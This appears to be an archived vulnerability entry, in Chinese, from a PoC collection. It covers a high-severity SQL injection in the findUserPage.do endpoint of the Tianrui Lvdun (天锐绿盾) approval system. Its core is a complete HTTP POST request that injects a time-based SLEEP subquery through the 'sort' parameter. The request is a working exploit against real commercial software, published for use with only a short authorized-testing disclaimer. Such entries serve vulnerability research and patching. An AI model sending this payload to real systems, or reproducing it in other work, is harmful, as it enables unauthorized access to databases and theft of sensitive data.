---
title: 天锐绿盾审批系统 findUserPage.do sql注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 天锐绿盾
product: 天锐绿盾审批系统
published: '2025-08-21'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9967.html
biupoc_url: https://poc.biu.life/ti/vLpUHHk4rpdZTDVeKB6I4i90TscaTS4DVLpZ5mSXp0ye__zQFuOnImweC2RJthBKXkOEYVTVZmWR4X1mYcNNmdTNchC4s618OeX8EzAS9FwQt40
references:
- https://mrxn.net/jswz/trwfe-findUserPage-sqli.html
- https://cn-sec.com/archives/5043905.html
- https://mrxn.net/jswz/trwfe-findUserPageExcludeCurrentUser-sqli.html
---

# 天锐绿盾审批系统 findUserPage.do sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vLpUHHk4rpdZTDVeKB6I4i90TscaTS4DVLpZ5mSXp0ye__zQFuOnImweC2RJthBKXkOEYVTVZmWR4X1mYcNNmdTNchC4s618OeX8EzAS9FwQt40) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：天锐绿盾审批系统
- **收录日期**：2025-08-21
- **PoC 状态**：Public

## 描述

天锐绿盾审批系统 findUserPage.do 存在sql注入漏洞，攻击者可利用此漏洞获取数据库敏感信息。

## PoC

```http
POST /trwfe/user/findUserPage.do HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 74
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

userName=&deptId=0&page=1&rows=10&sort=(SELECT * FROM (SELECT(SLEEP(0)))x)
```

独立文件：[`pocs/2025/2025_天锐绿盾审批系统-finduserpage-do-sql注入漏洞.http`](../../pocs/2025/2025_天锐绿盾审批系统-finduserpage-do-sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9967.html
- https://mrxn.net/jswz/trwfe-findUserPage-sqli.html
- https://cn-sec.com/archives/5043905.html
- https://mrxn.net/jswz/trwfe-findUserPageExcludeCurrentUser-sqli.html
